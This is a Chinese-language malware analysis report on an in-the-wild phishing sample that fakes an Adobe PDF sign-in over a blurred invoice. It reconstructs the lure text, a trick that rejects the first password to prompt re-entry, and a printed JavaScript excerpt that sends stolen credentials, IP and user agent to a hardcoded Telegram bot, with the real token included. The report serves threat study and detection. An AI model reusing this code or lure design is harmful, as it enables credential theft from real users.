# [sample] 2025-07 仿 Adobe PDF 发票登录框叠加两次密码校验与硬编码 Telegram Bot 外传样本

* **攻击类型**：Web 凭据钓鱼（Credential Phishing）· 模糊发票背景叠加高仿 Adobe PDF 预填邮箱登录弹窗，采用“首次故意报错诱导重输”机制并通过硬编码 Telegram Bot 外传口令与 IP 画像
* **活跃时间与地区**：2025-07-25 首次捕获（MalwareBazaar 在野样本）· 定向针对目标邮箱 `mars@mv.ru` 投递，单样本磁盘文件体积 72,367 字节（以 `</script><html>` 开头的 HTML/JS 混合体，落盘扩展名为 `.js`）
* **涉事软件与样本**：
  * 伪装品牌与界面：高仿 `Adobe PDF` 文档解锁弹窗（引用 `static.adobelogin.com/clients/virgoweb-2020/4x_817cf14a2f3fcff4ee6d4e35c5026779.png` 图标与 `pngtoico.io` 提供的 `excel_24.ico` 图标），背景为内嵌 Base64 JPEG 的模糊 `$2,500.00` 发票单据（显示 `Your Service Company`、`Powered by PayPal`）
  * 依赖外部脚本与 IP 查询接口：`cdnjs.cloudflare.com/ajax/libs/crypto-js/4.0.0/crypto-js.min.js`、`cdnjs.cloudflare.com/ajax/libs/jquery/1.9.1/jquery.min.js`、`https://api.ipify.org?format=json`、`https://ip-api.com/${IP}`
  * Telegram 外传通道：`https://api.telegram.org/bot7550809497:AAHb4dq5_b0c33sdPzSwMtqvbZ9s3YlP6GA/sendMessage`（`chat_id = "6282995933"`）
  * 本地收尾跳转路径：`file:///C:/Users/USER/Downloads/Invoice_FAC_0031.pdf`
  * 样本 SHA-256：`db7d62a6f2efa57163ff7380ff561ca89b32a86c9da12904779d5acd93afbe4f`
  * 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/InvoiceAES-TelegramPhish_db7d62a6f2ef_db7d62a6f2efa57163ff7380ff561ca89b32a86c9da12904779d5acd93afbe4f.zip` 与 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/InvoiceAES-TelegramPhish_db7d62a6f2efa571.js`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：模糊付款发票背景与只读预填邮箱登录框渲染

* **行为序列与强迫交互**：
  1. 受害者打开该 72,367 字节文档实体后，页面立即加载一张带有 `filter: blur(3px)` 高斯模糊特效的 `$2,500.00` 商业发票 Base64 图片（`#Image1`）铺满全屏背景，并在页面加载完成时静默请求 `https://api.ipify.org?format=json` 获取受害者公网 IP 写入隐藏节点 `#gfg`。
  2. 页面中央悬浮登录表单 `#wb_Form1`，脚本自动将硬编码变量 `box = "mars@mv.ru"` 填入只读输入框 `Editbox2`，同时将只读标题框 `Editbox1` 设为 `"Adobe PDF"`，营造“待收付款发票已就绪、需验证收件人邮箱密码方可查看”的视觉场景。
* **真实诱骗原话 / 界面文案**：

> **【Adobe PDF 解锁登录弹窗文案】**
> * `"Adobe PDF"`（标题栏品牌标识）
> * `"SIGN IN TO VIEW DOCUMENT"`（登录以查看文档——红色醒目引导标题）
> * `"mars@mv.ru"`（只读预填的受害者邮箱地址；占位符为 `"Email Address"`）
> * `"Password"`（密码——输入框占位文本）
> * `"View Document"`（查看文档——红色提交按钮文案）

![阶段 1 实景（本机实拍）：脱机渲染的模糊 2500 美元发票背景（可见 INVOICE 与 PayPal 标识）与中央悬浮登录模态框，显示 Adobe PDF、红色 SIGN IN TO VIEW DOCUMENT 提示、预填邮箱 mars@mv.ru、Password 输入框与红色 View Document 按钮](../../assets/samples/web/db7d62a6f2ef_offline_browser.png)

#### 阶段 2：前端口令格式拦截与首次提交故意报错诱使二次核对

* **行为序列与强迫交互**：
  1. 受害者点击 `"View Document"` 后，脚本拦截表单默认提交（`event.preventDefault()`），先校验邮箱非空及格式、密码非空且长度不少于 5 位；若不满足，则在 1.5 秒后清空输入框并显示红色错误提示。
  2. 当受害者首次输入超过 5 位的有效口令（`pswd.length > 5 && count < 1`）时，脚本**立即在后台静默窃取并外传该次口令**，但故意延迟 1.5 秒清空密码框并向受害者报错 `"Password error try again."`，诱使受害者误以为敲错密码而再次输入真实常用密码（`count++`）。
* **真实诱骗原话 / 界面文案**：

> **【表单前端校验与故意报错重输提示】**
> * `"Email can't be empty! please try again."`（邮箱不能为空！请重试。）
> * `"Password can't be empty! please try again."`（密码不能为空！请重试。）
> * `"Password too short! please try again."`（密码过短！请重试。）
> * `"Password error try again."`（密码错误，请重试。——首次成功窃密后故意触发的二次输入诱导语）

#### 阶段 3：硬编码 Telegram Bot 直传窃密与本地虚假 PDF 重定向收尾

* **行为序列与强迫交互**：
  1. 无论首次提交（标记为 `****EXCEL LOGS {Login Access}****`）还是二次提交（标记为 `****PAYMENT INVOICE LOgs {Login Access}****`），脚本均将受害者邮箱、明文密码、`https://ip-api.com/${IP}` 地理查询链接以及 `navigator.userAgent` 组装为文本消息，直接通过 `$.ajax` `POST` 至硬编码 Telegram Bot 接口 `https://api.telegram.org/bot7550809497:AAHb4dq5_b0c33sdPzSwMtqvbZ9s3YlP6GA/sendMessage`（`chat_id = "6282995933"`）。
  2. 二次外传发出 2 秒后，脚本调用 `window.location.assign("file:///C:/Users/USER/Downloads/Invoice_FAC_0031.pdf")` 尝试跳转本地下载路径完成收尾；文件末尾另残存一段 `CryptoJS.AES.decrypt`（硬编码 `key = "8525965283890"`、`iv = "4842043763"`）调用片段。
* **真实诱骗原话 / 界面文案**：本阶段为后台 Telegram API 外传与页面跳转阶段，无新增可见诱骗文案。

---

### 真实样本静态逆向与代码对抗特征

* **关键 Telegram Bot 硬编码、IP 富化及两次提交外传逻辑**（摘自本地样本 `InvoiceAES-TelegramPhish_db7d62a6f2efa571.js`）：
  * 样本将攻击者 Telegram Bot 令牌、目标邮箱、公网 IP 探针与“首次报错重输”逻辑直接暴露在可静态解析的脚本层中：

```javascript
var token = '7550809497:AAHb4dq5_b0c33sdPzSwMtqvbZ9s3YlP6GA';
var chat_id = "6282995933";
var box = "mars@mv.ru";

$(document).ready(function() {
  $.getJSON("https://api.ipify.org?format=json", (data) => { $("#gfg").html(data.ip); });
});

// 首次有效口令提交：静默发送至 Telegram Bot 后故意提示密码错误诱导二次确认
}else if (pswd.length > 5 && count < 1) {
  var IP = document.getElementById('gfg').textContent;
  var message = `****EXCEL LOGS {Login Access}****\r\nEmail: mars@mv.ru\r\nPassword: ${pswd}\r\nIP: https://ip-api.com/${IP}\r\nUser-Agent: ${navigator.userAgent}\r\n************`;
  var settings = {
    "async": true, "crossDomain": true,
    "url": "https://api.telegram.org/bot" + token + "/sendMessage",
    "method": "POST",
    "headers": {"Content-Type": "application/json", "cache-control": "no-cache"},
    "data": JSON.stringify({"chat_id": chat_id, "text": message})
  };
  $.ajax(settings).done();
  setTimeout(() => { document.getElementById("Editbox3").value = ""; document.getElementById("errtxt").innerHTML = "Password error try again."; }, 1500);
  setTimeout(() => { document.getElementById("errtxt").innerHTML = ""; count++; }, 5000);
} else {
  // 二次提交外传后跳转预设本地发票 PDF 路径
  ...
  setTimeout(() => { window.location.assign("file:///C:/Users/USER/Downloads/Invoice_FAC_0031.pdf"); }, 2000);
}
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无（本档案基于本地捕获在野恶意样本静态逆向与脱机渲染取证撰写）。
* **真实下载样本**：
  * MalwareBazaar 在野样本池捕获实样 | SHA-256：`db7d62a6f2efa57163ff7380ff561ca89b32a86c9da12904779d5acd93afbe4f`
  * 本地样本总库归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/InvoiceAES-TelegramPhish_db7d62a6f2ef_db7d62a6f2efa57163ff7380ff561ca89b32a86c9da12904779d5acd93afbe4f.zip`
  * 本地样本总库载荷：[InvoiceAES-TelegramPhish_db7d62a6f2efa571.js](file:///C:/my_huawei/端安全检测智能体/样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/InvoiceAES-TelegramPhish_db7d62a6f2efa571.js)
